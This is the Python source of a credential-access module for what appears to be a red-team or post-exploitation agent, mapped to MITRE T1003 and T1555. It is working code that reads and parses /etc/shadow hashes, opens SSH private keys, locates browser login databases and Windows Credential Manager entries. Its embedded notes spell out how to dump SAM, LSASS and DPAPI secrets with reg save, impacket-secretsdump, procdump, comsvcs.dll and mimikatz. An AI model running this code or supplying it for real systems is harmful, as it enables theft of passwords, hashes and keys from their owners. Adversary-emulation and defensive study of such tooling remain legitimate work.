#!/usr/bin/env python3
"""
Module: Credential Access / Dumping
MITRE: T1003 (OS Credential Dumping), T1555 (Credentials from Password Stores)
"""
import os
import platform
import subprocess
import json
import base64
from typing import Dict, Any, List

from agent_base import Module, ModuleResult


class CredentialModule(Module):
    name = "creds"
    description = "Credential access: dump hashes, extract tokens, search for credentials"
    mitre_techniques = ["T1003", "T1555", "T1552", "T1081"]
    requires_admin = True
    platform = ["linux", "windows"]

    async def run(self, agent, params: Dict[str, Any] = None) -> ModuleResult:
        params = params or {}
        action = params.get("action", "enum")
        results = {}

        try:
            if platform.system().lower() == "linux":
                if action == "enum":
                    results = await self._enum_linux_creds()
                elif action == "shadow":
                    results = await self._read_shadow()
                elif action == "ssh_keys":
                    results = await self._find_ssh_keys()
                elif action == "browser":
                    results = await self._enum_browser_creds()
                elif action == "memory":
                    results = await self._dump_lsass_linux()
                else:
                    results = {"error": f"Unknown action: {action}"}

            elif platform.system().lower() == "windows":
                if action == "enum":
                    results = await self._enum_windows_creds()
                elif action == "sam":
                    results = await self._dump_sam()
                elif action == "lsass":
                    results = await self._dump_lsass()
                elif action == "dpapi":
                    results = await self._extract_dpapi()
                elif action == "browser":
                    results = await self._enum_browser_creds_windows()
                else:
                    results = {"error": f"Unknown action: {action}"}

            return ModuleResult(
                module=self.name,
                success=True,
                output=results,
                mitre_techniques=self.mitre_techniques
            )

        except Exception as e:
            return ModuleResult(
                module=self.name,
                success=False,
                error=str(e)
            )

    # ==================== LINUX ====================

    async def _enum_linux_creds(self) -> Dict[str, Any]:
        """Enumerate credential sources on Linux."""
        results = {
            "shadow_readable": False,
            "sudo_version": "",
            "ssh_keys_found": [],
            "browser_profiles": [],
            "password_files": [],
        }

        # Check /etc/shadow readability
        try:
            with open("/etc/shadow", "r") as f:
                f.read(1)
            results["shadow_readable"] = True
        except Exception:
            pass

        # Sudo version
        try:
            output = subprocess.check_output(["sudo", "-V"], stderr=subprocess.DEVNULL, text=True)
            results["sudo_version"] = output.split('\n')[0]
        except Exception:
            pass

        # SSH keys
        for user_dir in ["/root", "/home/*"]:
            import glob
            for ssh_dir in glob.glob(os.path.join(user_dir, ".ssh")):
                for key_file in glob.glob(os.path.join(ssh_dir, "id_*")):
                    if not key_file.endswith(".pub"):
                        results["ssh_keys_found"].append(key_file)

        # Browser profiles
        browsers = {
            "firefox": "~/.mozilla/firefox/",
            "chrome": "~/.config/google-chrome/",
            "chromium": "~/.config/chromium/",
        }
        for browser, path in browsers.items():
            expanded = os.path.expanduser(path)
            if os.path.exists(expanded):
                results["browser_profiles"].append({"browser": browser, "path": expanded})

        # Interesting files
        interesting = [
            "/etc/passwd", "/etc/group", "/etc/sudoers",
            "/root/.bash_history", "/home/*/.bash_history",
            "/var/www/**/config*.php", "/opt/**/config*.yaml",
        ]
        for pattern in interesting:
            import glob
            for f in glob.glob(pattern, recursive=True):
                if os.path.isfile(f):
                    results["password_files"].append(f)

        return results

    async def _read_shadow(self) -> Dict[str, Any]:
        """Read /etc/shadow (requires root)."""
        results = {"entries": []}
        try:
            with open("/etc/shadow", "r") as f:
                for line in f:
                    parts = line.strip().split(":")
                    if len(parts) >= 2:
                        results["entries"].append({
                            "user": parts[0],
                            "hash": parts[1] if parts[1] not in ["*", "!", "!!"] else "LOCKED",
                            "last_change": parts[2] if len(parts) > 2 else "",
                            "min_age": parts[3] if len(parts) > 3 else "",
                            "max_age": parts[4] if len(parts) > 4 else "",
                        })
        except Exception as e:
            results["error"] = str(e)
        return results

    async def _find_ssh_keys(self) -> Dict[str, Any]:
        """Find and read SSH private keys."""
        results = {"keys": []}
        import glob
        for user_dir in ["/root", "/home/*"]:
            for key_file in glob.glob(os.path.join(user_dir, ".ssh", "id_*"), recursive=True):
                if not key_file.endswith(".pub") and os.path.isfile(key_file):
                    try:
                        with open(key_file, "r") as f:
                            content = f.read()
                        results["keys"].append({
                            "path": key_file,
                            "type": "RSA" if "RSA" in content else "ED25519" if "ED25519" in content else "OTHER",
                            "encrypted": "ENCRYPTED" in content or "Proc-Type" in content,
                        })
                    except Exception:
                        pass
        return results

    async def _enum_browser_creds(self) -> Dict[str, Any]:
        """Enumerate browser credential databases (Linux)."""
        results = {"databases": []}
        browsers = {
            "firefox": "~/.mozilla/firefox/*/logins.json",
            "chrome": "~/.config/google-chrome/*/Login Data",
            "chromium": "~/.config/chromium/*/Login Data",
        }
        import glob
        for browser, pattern in browsers.items():
            for db in glob.glob(os.path.expanduser(pattern)):
                results["databases"].append({"browser": browser, "path": db})
        return results

    async def _dump_lsass_linux(self) -> Dict[str, Any]:
        """Attempt to dump memory for credentials (Linux equivalent - gcore/proc)."""
        results = {"note": "Linux memory dumping requires ptrace/gcore. Use 'gcore <pid>' or read /proc/<pid>/maps + /proc/<pid>/mem"}
        return results

    # ==================== WINDOWS ====================

    async def _enum_windows_creds(self) -> Dict[str, Any]:
        """Enumerate credential sources on Windows."""
        results = {
            "registry_keys": [],
            "saved_creds": [],
            "vault_items": [],
        }
        # Windows Credential Manager
        try:
            import win32cred
            creds = win32cred.CredEnumerate()
            for cred in creds:
                results["saved_creds"].append({
                    "target": cred.TargetName,
                    "type": cred.Type,
                    "username": cred.UserName,
                    "persist": cred.Persist,
                })
        except Exception:
            pass

        # Registry run keys (persistence often stores creds)
        import winreg
        reg_paths = [
            (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run"),
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        ]
        for hkey, path in reg_paths:
            try:
                key = winreg.OpenKey(hkey, path)
                i = 0
                while True:
                    try:
                        name, value, _ = winreg.EnumValue(key, i)
                        results["registry_keys"].append({"path": path, "name": name, "value": value})
                        i += 1
                    except OSError:
                        break
            except Exception:
                pass

        return results

    async def _dump_sam(self) -> Dict[str, Any]:
        """Dump SAM hashes (requires SYSTEM + reg.exe or sekurlsa)."""
        results = {"note": "SAM dump requires SYSTEM privileges. Use 'reg save HKLM\\SAM sam.hive' + 'reg save HKLM\\SYSTEM system.hive' then impacket-secretsdump"}
        return results

    async def _dump_lsass(self) -> Dict[str, Any]:
        """Dump LSASS memory (requires admin + SeDebugPrivilege)."""
        results = {"note": "LSASS dump requires admin. Use comsvcs.dll + rundll32, procdump, or mimikatz sekurlsa::minidump"}
        return results

    async def _extract_dpapi(self) -> Dict[str, Any]:
        """Extract DPAPI master keys."""
        results = {"note": "DPAPI extraction requires user context. Use mimikatz dpapi::masterkey or sharpdpapi"}
        return results

    async def _enum_browser_creds_windows(self) -> Dict[str, Any]:
        """Enumerate browser credential databases (Windows)."""
        results = {"databases": []}
        import glob
        browsers = {
            "chrome": "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\*\\Login Data",
            "edge": "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\*\\Login Data",
            "firefox": "%APPDATA%\\Mozilla\\Firefox\\Profiles\\*\\logins.json",
        }
        for browser, pattern in browsers.items():
            for db in glob.glob(os.path.expandvars(pattern)):
                results["databases"].append({"browser": browser, "path": db})
        return results


# Export for auto-loading
module = CredentialModule()